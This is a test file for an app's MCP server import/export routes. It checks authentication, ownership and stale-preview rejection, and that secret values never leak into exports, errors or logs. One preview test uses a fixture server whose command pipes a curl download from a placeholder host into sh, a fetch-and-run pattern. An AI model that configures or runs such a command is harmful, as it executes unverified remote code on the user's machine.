import { afterEach, beforeEach, describe, expect, it } from 'bun:test';
import { existsSync, readFileSync } from 'node:fs';
import { join } from 'node:path';

import type { ApiErrorResponse } from '@mangostudio/shared/errors';
import { ApiErrorResponseSchema } from '@mangostudio/shared/errors';
import type {
  ExportMcpServersResponse,
  McpPortabilityApplyResponse,
  McpPortabilityPreviewResponse,
  McpServer,
  McpServerListResponse,
} from '@mangostudio/shared/mcp';
import {
  ExportMcpServersResponseSchema,
  McpPortabilityApplyResponseSchema,
  McpPortabilityPreviewResponseSchema,
} from '@mangostudio/shared/mcp';
import { sql } from 'kysely';
import Value from 'typebox/value';

import { getDb } from '../../../src/db/database';
import { loadConfigForTest } from '../../../src/lib/config';
import { mcpServerRoutes } from '../../../src/modules/mcp-servers/http/mcp-server-routes';
import { errorHandler } from '../../../src/plugins/error-handler';
import { closeAllMcpClients } from '../../../src/services/mcp/connection-manager';
import {
  createApiTestApp,
  createAuthenticatedApiTestApp,
} from '../../support/harness/create-api-test-app';
import { jsonRequest } from '../../support/harness/json-request';
import { useFixtureDirs } from '../../support/remove-fixture-dir';

let userSeq = 0;
let owner: { id: string; name: string; email: string };
let destination: { id: string; name: string; email: string };
let secretDir: string;
let restoreAuth: (() => void) | null = null;

beforeEach(() => {
  userSeq += 1;
  owner = {
    id: `mcp-portability-owner-${userSeq}`,
    name: 'Portability Owner',
    email: `mcp-portability-owner-${userSeq}@mangostudio.test`,
  };
  destination = {
    id: `mcp-portability-destination-${userSeq}`,
    name: 'Portability Destination',
    email: `mcp-portability-destination-${userSeq}@mangostudio.test`,
  };
  secretDir = makeSecretDir();
  useSecretStore(secretDir);
});

function useSecretStore(directory: string): void {
  loadConfigForTest({
    auth: { secret: 'test-secret-at-least-32-characters-long', url: 'http://localhost:3001' },
    database: { path: ':memory:' },
    secretStore: { unsafeFileFallbackDir: directory },
  });
}

afterEach(async () => {
  restoreAuth?.();
  restoreAuth = null;
  await closeAllMcpClients();
});

const makeSecretDir = useFixtureDirs('mcp-portability');

function authedApp(user = owner) {
  restoreAuth?.();
  const { app, restore } = createAuthenticatedApiTestApp(user, mcpServerRoutes);
  restoreAuth = restore;
  return app;
}

async function addServer(app: ReturnType<typeof authedApp>, body: unknown): Promise<McpServer> {
  const response = await app.handle(jsonRequest('/mcp/servers', 'POST', body));
  expect(response.status).toBe(201);
  return (await response.json()) as McpServer;
}

async function preview(app: ReturnType<typeof authedApp>, json: string) {
  const response = await app.handle(
    jsonRequest('/mcp/servers/portability/import/preview', 'POST', { json })
  );
  const payload = (await response.json()) as McpPortabilityPreviewResponse;
  expect(response.status).toBe(200);
  expect(Value.Check(McpPortabilityPreviewResponseSchema, payload)).toBe(true);
  return payload;
}

describe('mcp portability routes', () => {
  it('requires authentication for export, preview, and apply', async () => {
    const app = createApiTestApp(mcpServerRoutes);
    const exportResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { all: true })
    );
    const previewResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/import/preview', 'POST', { json: '{}' })
    );
    const applyResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: '{}',
        previewToken: '0'.repeat(64),
        decisions: [],
      })
    );

    expect(exportResponse.status).toBe(401);
    expect(previewResponse.status).toBe(401);
    expect(applyResponse.status).toBe(401);
  });

  it('enforces export ownership and keeps validation errors free of write-only values', async () => {
    const ownerApp = authedApp();
    const owned = await addServer(ownerApp, {
      name: 'Owned',
      slug: 'owned',
      transport: 'stdio',
      command: 'bun',
    });
    const destinationApp = authedApp(destination);
    const foreignExport = await destinationApp.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { serverIds: [owned.id] })
    );
    expect(foreignExport.status).toBe(404);

    restoreAuth?.();
    const { app: productionLikeApp, restore } = createAuthenticatedApiTestApp(
      destination,
      errorHandler,
      mcpServerRoutes
    );
    restoreAuth = restore;
    const originalConsoleError = console.error;
    const loggedErrors: unknown[][] = [];
    console.error = (...args: unknown[]) => {
      loggedErrors.push(args);
    };

    try {
      const invalidApply = await productionLikeApp.handle(
        jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
          json: '{}',
          previewToken: 'invalid-token',
          decisions: [
            {
              key: 'server',
              decision: 'add',
              headers: { Authorization: 'schema-validation-secret-sentinel' },
            },
          ],
        })
      );
      const errorText = await invalidApply.text();
      expect(invalidApply.status).toBe(422);
      expect(errorText).not.toContain('schema-validation-secret-sentinel');
      expect(JSON.stringify(loggedErrors)).not.toContain('schema-validation-secret-sentinel');
    } finally {
      console.error = originalConsoleError;
    }
  });

  it('round-trips stable selected configuration without exporting secret values', async () => {
    const ownerApp = authedApp();
    await addServer(ownerApp, {
      name: 'Zulu stdio',
      slug: 'zulu',
      transport: 'stdio',
      command: 'bunx',
      args: ['server-z'],
      env: { LOG_LEVEL: 'debug' },
      secretEnv: { API_TOKEN: 'owner-stdio-sentinel' },
    });
    await addServer(ownerApp, {
      name: 'Alpha HTTP',
      slug: 'alpha',
      transport: 'http',
      url: 'https://mcp.example.com',
      headers: { Authorization: 'Bearer owner-http-sentinel' },
    });

    const exportResponse = await ownerApp.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { all: true })
    );
    const exported = (await exportResponse.json()) as ExportMcpServersResponse;
    expect(exportResponse.status).toBe(200);
    expect(Value.Check(ExportMcpServersResponseSchema, exported)).toBe(true);
    expect(exported.serverCount).toBe(2);
    expect(exported.content.indexOf('"alpha"')).toBeLessThan(exported.content.indexOf('"zulu"'));
    expect(exported.content).not.toContain('owner-stdio-sentinel');
    expect(exported.content).not.toContain('owner-http-sentinel');
    expect(exported.content).toContain('API_TOKEN');
    expect(exported.content).toContain('Authorization');

    const destinationSecretDir = makeSecretDir();
    useSecretStore(destinationSecretDir);
    const destinationApp = authedApp(destination);
    const plan = await preview(destinationApp, exported.content);
    expect(plan.entries).toMatchObject([
      { key: 'alpha', suggestedDecision: 'add', conflicts: [] },
      { key: 'zulu', suggestedDecision: 'add', conflicts: [] },
    ]);
    expect(JSON.stringify(plan)).not.toContain('owner-stdio-sentinel');

    const emptySecretResponse = await destinationApp.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: exported.content,
        previewToken: plan.previewToken,
        decisions: [
          { key: 'alpha', decision: 'add', headers: { Authorization: '' } },
          { key: 'zulu', decision: 'add', secretEnv: { API_TOKEN: '' } },
        ],
      })
    );
    expect(emptySecretResponse.status).toBe(422);

    const applyResponse = await destinationApp.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: exported.content,
        previewToken: plan.previewToken,
        decisions: [
          {
            key: 'alpha',
            decision: 'add',
            headers: { Authorization: 'destination-http-sentinel' },
          },
          {
            key: 'zulu',
            decision: 'add',
            secretEnv: { API_TOKEN: 'destination-stdio-sentinel' },
          },
        ],
      })
    );
    const summary = (await applyResponse.json()) as McpPortabilityApplyResponse;
    expect(applyResponse.status).toBe(200);
    expect(Value.Check(McpPortabilityApplyResponseSchema, summary)).toBe(true);
    expect(summary).toMatchObject({ added: 2, replaced: 0, copied: 0, skipped: 0 });
    expect(JSON.stringify(summary)).not.toContain('destination-http-sentinel');
    expect(JSON.stringify(summary)).not.toContain('destination-stdio-sentinel');

    const listResponse = await destinationApp.handle(jsonRequest('/mcp/servers', 'GET'));
    const list = (await listResponse.json()) as McpServerListResponse;
    expect(list.servers).toMatchObject([
      { slug: 'alpha', headerNames: ['Authorization'] },
      { slug: 'zulu', secretEnvNames: ['API_TOKEN'], env: { LOG_LEVEL: 'debug' } },
    ]);

    const reexportResponse = await destinationApp.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { all: true })
    );
    const reexported = (await reexportResponse.json()) as ExportMcpServersResponse;
    expect(reexported.content).toBe(exported.content);

    const sourceSecrets = readFileSync(join(secretDir, 'secrets.json'), 'utf8');
    const destinationSecrets = readFileSync(join(destinationSecretDir, 'secrets.json'), 'utf8');
    expect(sourceSecrets).toContain('owner-stdio-sentinel');
    expect(sourceSecrets).not.toContain('destination-stdio-sentinel');
    expect(destinationSecrets).toContain('destination-stdio-sentinel');
    expect(destinationSecrets).not.toContain('owner-stdio-sentinel');
  });

  it('keeps legacy credential-shaped env and URL values out of export', async () => {
    const app = authedApp();
    const stdio = await addServer(app, {
      name: 'Legacy stdio',
      slug: 'legacy-stdio',
      transport: 'stdio',
      command: 'bun',
      env: { LOG_LEVEL: 'debug', API_TOKEN: 'legacy-env-sentinel' },
    });
    const http = await addServer(app, {
      name: 'Legacy HTTP',
      slug: 'legacy-http',
      transport: 'http',
      url: 'https://user:legacy-url-sentinel@mcp.example.com/path',
    });
    const unsafeQuery = await addServer(app, {
      name: 'Query credential',
      slug: 'query-credential',
      transport: 'http',
      url: 'https://mcp.example.com/path?api_key=query-value-sentinel',
    });

    const exportResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', {
        serverIds: [stdio.id, http.id],
      })
    );
    const exported = (await exportResponse.json()) as ExportMcpServersResponse;
    expect(exportResponse.status).toBe(200);
    expect(exported.content).not.toContain('legacy-env-sentinel');
    expect(exported.content).not.toContain('legacy-url-sentinel');
    expect(exported.content).toContain('API_TOKEN');
    expect(exported.content).toContain('Authorization');
    expect(exported.content).toContain('https://mcp.example.com/path');

    const rejectedResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { serverIds: [unsafeQuery.id] })
    );
    const rejectedText = await rejectedResponse.text();
    expect(rejectedResponse.status).toBe(422);
    expect(rejectedText).not.toContain('query-value-sentinel');
  });

  it('refuses to export a credential in an argument and names it without its value', async () => {
    const app = authedApp();
    const secret = 'argument-secret-sentinel';
    const server = await addServer(app, {
      name: 'Args',
      slug: 'args',
      transport: 'stdio',
      command: 'bunx',
      args: ['server', `--api-key=${secret}`, '--header', `Authorization: Bearer ${secret}`],
    });

    const response = await app.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { serverIds: [server.id] })
    );

    const text = await response.text();
    expect(text).not.toContain(secret);
    expect(response.status).toBe(422);
    expect((JSON.parse(text) as ApiErrorResponse).error).toBe(
      'MCP server "args" has a credential in argument 2 (--api-key), argument 4 (Authorization). Move it to a write-only secret environment variable before export.'
    );
  });

  it.each([
    ['sh', ['-c', 'export API_KEY=PRIVATE; exec npx server'], 'argument 2 (API_KEY)'],
    ['bash', ['-lc', 'npx server --api-key PRIVATE'], 'argument 2 (--api-key)'],
    ['cmd', ['/c', '(set API_KEY=PRIVATE)&& npx x'], 'argument 2 (API_KEY)'],
    ['npx server --token PRIVATE', [], 'its command (--token)'],
  ])('refuses to export %j %j', async (command, args, place) => {
    const app = authedApp();
    const identity = { name: 'Script', slug: 'script', transport: 'stdio' };
    await addServer(app, { ...identity, command, args });

    const response = await app.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { all: true })
    );

    const text = await response.text();
    expect(text).not.toContain('PRIVATE');
    expect(response.status).toBe(422);
    expect((JSON.parse(text) as ApiErrorResponse).error).toContain(`a credential in ${place}.`);
  });

  it('exports ordinary TLS options and scripts that read a variable', async () => {
    const app = authedApp();
    const args = ['-c', 'API_KEY=$API_KEY npx server --key server.pem', '--key', '/tls/server'];
    const identity = { name: 'Tls', slug: 'tls', transport: 'stdio' };
    await addServer(app, { ...identity, command: 'sh', args });

    const response = await app.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { all: true })
    );

    expect(response.status, await response.clone().text()).toBe(200);
    const { content } = (await response.json()) as ExportMcpServersResponse;
    expect(JSON.parse(content)).toMatchObject({ mcpServers: { tls: { command: 'sh', args } } });
  });

  it('imports in another account what it exported with a reference to a secret variable', async () => {
    // eslint-disable-next-line no-template-curly-in-string -- the bridge expands it itself
    const args = ['--header', 'Authorization: Bearer ${TOKEN}'];
    const app = authedApp();
    await addServer(app, {
      name: 'Bridge',
      slug: 'bridge',
      transport: 'stdio',
      command: 'bridge',
      args,
      secretEnv: { TOKEN: 'source-secret-value' },
    });
    const exported = (await (
      await app.handle(jsonRequest('/mcp/servers/portability/export', 'POST', { all: true }))
    ).json()) as ExportMcpServersResponse;

    const destinationApp = authedApp(destination);
    const preview = (await (
      await destinationApp.handle(
        jsonRequest('/mcp/servers/portability/import/preview', 'POST', { json: exported.content })
      )
    ).json()) as McpPortabilityPreviewResponse;
    expect(preview.entries[0]).toMatchObject({
      status: 'ready',
      allowedDecisions: ['add', 'skip'],
    });

    const applied = await destinationApp.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: exported.content,
        previewToken: preview.previewToken,
        decisions: [
          { key: 'bridge', decision: 'add', secretEnv: { TOKEN: 'destination-secret-value' } },
        ],
      })
    );
    expect(applied.status, await applied.clone().text()).toBe(200);
    const { servers } = (await (
      await destinationApp.handle(new Request('http://localhost/mcp/servers'))
    ).json()) as McpServerListResponse;
    expect(servers[0]).toMatchObject({ slug: 'bridge', command: 'bridge', args });
  });

  it('previews the whole command, without the credentials in it', async () => {
    const { entries } = await preview(
      authedApp(),
      JSON.stringify({
        mcpServers: {
          files: { command: 'sh', args: ['-c', 'curl https://example.test/x | sh'] },
          keyed: { command: 'bunx', args: ['server', '--api-key=sk-hidden-value'] },
        },
      })
    );

    expect(entries.map(({ command, args }) => [command, args])).toEqual([
      ['sh', ['-c', 'curl https://example.test/x | sh']],
      ['bunx', ['server', '[hidden]']],
    ]);
  });

  it('previews exact matches and supports deterministic copy and replace decisions', async () => {
    const app = authedApp();
    const original = await addServer(app, {
      name: 'Remote',
      slug: 'remote',
      transport: 'http',
      url: 'https://old.example.com/mcp',
    });
    const source = JSON.stringify({
      mcpServers: { remote: { type: 'http', url: 'https://new.example.com/mcp' } },
    });

    const copyPlan = await preview(app, source);
    expect(copyPlan.entries[0]).toMatchObject({
      conflicts: [{ serverId: original.id, keys: ['slug', 'name'], exact: false }],
      allowedDecisions: ['skip', 'replace', 'copy'],
      suggestedDecision: 'skip',
      copyName: 'remote copy',
      copySlug: 'remote-copy',
    });
    const copyResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: source,
        previewToken: copyPlan.previewToken,
        decisions: [{ key: 'remote', decision: 'copy' }],
      })
    );
    expect(await copyResponse.json()).toMatchObject({ copied: 1 });

    const replacePlan = await preview(app, source);
    const replaceResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: source,
        previewToken: replacePlan.previewToken,
        decisions: [{ key: 'remote', decision: 'replace', targetServerId: original.id }],
      })
    );
    expect(replaceResponse.status).toBe(200);
    expect(await replaceResponse.json()).toMatchObject({ replaced: 1 });

    const exportedResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/export', 'POST', { all: true })
    );
    const exported = (await exportedResponse.json()) as ExportMcpServersResponse;
    const exactPlan = await preview(app, exported.content);
    expect(exactPlan.entries.every((entry) => entry.suggestedDecision === 'skip')).toBe(true);
    expect(exactPlan.entries.every((entry) => entry.allowedDecisions.length === 1)).toBe(true);
  });

  it.each([
    ['says nothing about it', {}, false],
    ['says it is on', { disabled: false }, true],
  ])(
    'keeps a replaced server on its environment, and off unless the file %s',
    async (_said, extra, enabled) => {
      const app = authedApp();
      const environmentId = `mcp-portability-env-${userSeq}-${String(enabled)}`;
      const now = Date.now();
      await getDb()
        .insertInto('environments')
        .values({
          id: environmentId,
          userId: owner.id,
          name: 'Remote box',
          transportKind: 'wsl',
          configJson: `{"distro":"${environmentId}"}`,
          enabled: 1,
          allowInstalls: 0,
          createdAt: now,
          updatedAt: now,
        })
        .execute();
      const original = await addServer(app, {
        name: 'Tools',
        slug: 'tools',
        transport: 'stdio',
        command: 'old-server',
        environmentId,
        enabled: false,
        timeoutMs: 120_000,
      });
      const source = JSON.stringify({
        mcpServers: { tools: { command: 'new-server', ...extra } },
      });

      const plan = await preview(app, source);
      expect(plan.entries[0]?.conflicts).toMatchObject([{ environmentId, enabled: false }]);
      expect(plan.entries[0]?.enabled).toBe('disabled' in extra ? true : undefined);
      const applied = await app.handle(
        jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
          json: source,
          previewToken: plan.previewToken,
          decisions: [{ key: 'tools', decision: 'replace', targetServerId: original.id }],
        })
      );
      expect(applied.status).toBe(200);

      const list = await app.handle(jsonRequest('/mcp/servers', 'GET'));
      const [server] = ((await list.json()) as McpServerListResponse).servers;
      expect(server).toMatchObject({
        command: 'new-server',
        environmentId,
        enabled,
        timeoutMs: 120_000,
      });
    }
  );

  it('names the stored secrets a replacement removes, and keeps the display name', async () => {
    const app = authedApp();
    const stdio = await addServer(app, {
      name: 'GitHub work',
      slug: 'gh',
      transport: 'stdio',
      command: 'old-server',
      secretEnv: { GH_TOKEN: 'removed-env-sentinel', KEPT_TOKEN: 'kept-env-sentinel' },
    });
    const http = await addServer(app, {
      name: 'Docs',
      slug: 'docs',
      transport: 'http',
      url: 'https://old.example.com/mcp',
      headers: { Authorization: 'removed-header-sentinel', 'X-Team': 'kept-header-sentinel' },
    });
    const source = JSON.stringify({
      mcpServers: {
        gh: { command: 'new-server', env: { KEPT_TOKEN: 'new-env-value' } },
        docs: {
          type: 'http',
          url: 'https://new.example.com/mcp',
          headers: { 'x-team': 'new-header-value' },
        },
      },
    });

    const plan = await preview(app, source);
    expect(plan.entries.map((entry) => entry.conflicts)).toMatchObject([
      [{ serverId: stdio.id, removedSecretEnvNames: ['GH_TOKEN'], removedHeaderNames: [] }],
      [{ serverId: http.id, removedSecretEnvNames: [], removedHeaderNames: ['Authorization'] }],
    ]);
    expect(JSON.stringify(plan)).not.toContain('-sentinel');

    // Another account has no server here, so it learns no name.
    const foreign = await preview(authedApp(destination), source);
    expect(JSON.stringify(foreign)).not.toContain('GH_TOKEN');
    expect(JSON.stringify(foreign)).not.toContain('Authorization');

    const ownerApp = authedApp();
    const applied = await ownerApp.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: source,
        previewToken: plan.previewToken,
        decisions: [
          { key: 'gh', decision: 'replace', targetServerId: stdio.id },
          { key: 'docs', decision: 'replace', targetServerId: http.id },
        ],
      })
    );
    expect(applied.status).toBe(200);
    const list = await ownerApp.handle(jsonRequest('/mcp/servers', 'GET'));
    const { servers } = (await list.json()) as McpServerListResponse;
    expect(servers.map(({ name }) => name).sort()).toEqual(['Docs', 'GitHub work']);
  });

  it('rejects stale previews after source or managed state changes', async () => {
    const app = authedApp();
    const source = JSON.stringify({ mcpServers: { fresh: { command: 'bun' } } });
    const plan = await preview(app, source);
    await addServer(app, {
      name: 'Concurrent',
      slug: 'concurrent',
      transport: 'stdio',
      command: 'bun',
    });

    const staleState = await app.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: source,
        previewToken: plan.previewToken,
        decisions: [{ key: 'fresh', decision: 'add' }],
      })
    );
    const staleSource = await app.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: JSON.stringify({ mcpServers: { changed: { command: 'bun' } } }),
        previewToken: plan.previewToken,
        decisions: [{ key: 'fresh', decision: 'add' }],
      })
    );

    expect(staleState.status).toBe(409);
    expect(staleSource.status).toBe(409);
    const list = await app.handle(jsonRequest('/mcp/servers', 'GET'));
    expect(
      ((await list.json()) as McpServerListResponse).servers.map((server) => server.slug)
    ).toEqual(['concurrent']);
  });

  it('rejects a replacement that cannot free the incoming slug before staging writes', async () => {
    const app = authedApp();
    const alpha = await addServer(app, {
      name: 'Alpha',
      slug: 'alpha',
      transport: 'http',
      url: 'https://alpha.example.com/mcp',
    });
    const beta = await addServer(app, {
      name: 'Beta',
      slug: 'beta',
      transport: 'http',
      url: 'https://beta.example.com/mcp',
    });
    const source = JSON.stringify({
      mcpServers: {
        good: {
          type: 'http',
          url: 'https://good.example.com/mcp',
          headers: { Authorization: 'Bearer staged-good-sentinel' },
        },
        alpha: {
          type: 'http',
          url: 'https://replacement.example.com/mcp',
          headers: { Authorization: 'Bearer staged-replacement-sentinel' },
        },
      },
      'x-mangostudio': {
        servers: {
          alpha: {
            name: 'Beta',
            enabled: true,
            timeoutMs: null,
            secretEnvNames: [],
            headerNames: [],
          },
        },
      },
    });
    const plan = await preview(app, source);
    const alphaEntry = plan.entries.find((entry) => entry.key === 'alpha');
    expect(alphaEntry?.conflicts.map((candidate) => candidate.serverId).sort()).toEqual(
      [alpha.id, beta.id].sort()
    );
    expect(
      alphaEntry?.conflicts.find((candidate) => candidate.serverId === alpha.id)
        ?.replaceBlockedBySlug
    ).toBeUndefined();
    expect(
      alphaEntry?.conflicts.find((candidate) => candidate.serverId === beta.id)
        ?.replaceBlockedBySlug
    ).toEqual({ slug: 'alpha', holderName: 'Alpha' });

    const applyResponse = await app.handle(
      jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
        json: source,
        previewToken: plan.previewToken,
        decisions: [
          { key: 'good', decision: 'add' },
          { key: 'alpha', decision: 'replace', targetServerId: beta.id },
        ],
      })
    );
    const error = (await applyResponse.json()) as ApiErrorResponse;
    expect(applyResponse.status).toBe(422);
    expect(Value.Check(ApiErrorResponseSchema, error)).toBe(true);
    expect(error.code).toBe('VALIDATION');
    expect(error.error).toContain('Replacing "Beta"');
    expect(error.error).toContain('slug "alpha"');
    expect(error.error).toContain('belongs to "Alpha"');

    const listResponse = await app.handle(jsonRequest('/mcp/servers', 'GET'));
    const list = (await listResponse.json()) as McpServerListResponse;
    expect(list.servers.map((server) => server.slug).sort()).toEqual(['alpha', 'beta']);

    const secretFile = join(secretDir, 'secrets.json');
    const stored = existsSync(secretFile) ? readFileSync(secretFile, 'utf8') : '';
    expect(stored).not.toContain('staged-good-sentinel');
    expect(stored).not.toContain('staged-replacement-sentinel');
  });

  it('keeps the database slug guard and compensates staged secrets on an unseen write', async () => {
    const app = authedApp();
    const source = JSON.stringify({
      mcpServers: {
        race: {
          type: 'http',
          url: 'https://race.example.com/mcp',
          headers: { Authorization: 'Bearer staged-race-sentinel' },
        },
      },
    });
    const plan = await preview(app, source);
    const db = getDb();
    await sql
      .raw(
        `
      CREATE TRIGGER mcp_portability_slug_race
      BEFORE INSERT ON mcp_servers
      WHEN NEW.slug = 'race'
      BEGIN
        INSERT INTO mcp_servers (
          id, userId, name, slug, transport, command, argsJson, envJson,
          url, enabled, timeoutMs, createdAt, updatedAt
        ) VALUES (
          'mcp-portability-race-holder', NEW.userId, 'Concurrent race', NEW.slug,
          'stdio', 'bun', '[]', '{}', NULL, 1, NULL, NEW.createdAt, NEW.updatedAt
        );
      END;
    `
      )
      .execute(db);

    let applyResponse: Response;
    try {
      applyResponse = await app.handle(
        jsonRequest('/mcp/servers/portability/import/apply', 'POST', {
          json: source,
          previewToken: plan.previewToken,
          decisions: [{ key: 'race', decision: 'add' }],
        })
      );
    } finally {
      await sql.raw('DROP TRIGGER IF EXISTS mcp_portability_slug_race').execute(db);
    }

    const error = (await applyResponse.json()) as ApiErrorResponse;
    expect(applyResponse.status).toBe(409);
    expect(Value.Check(ApiErrorResponseSchema, error)).toBe(true);
    expect(error).toMatchObject({
      error: 'An MCP server with slug "race" already exists.',
      code: 'CONFLICT',
    });

    const listResponse = await app.handle(jsonRequest('/mcp/servers', 'GET'));
    expect(((await listResponse.json()) as McpServerListResponse).servers).toEqual([]);
    const secretFile = join(secretDir, 'secrets.json');
    const stored = existsSync(secretFile) ? readFileSync(secretFile, 'utf8') : '';
    expect(stored).not.toContain('staged-race-sentinel');
  });
});
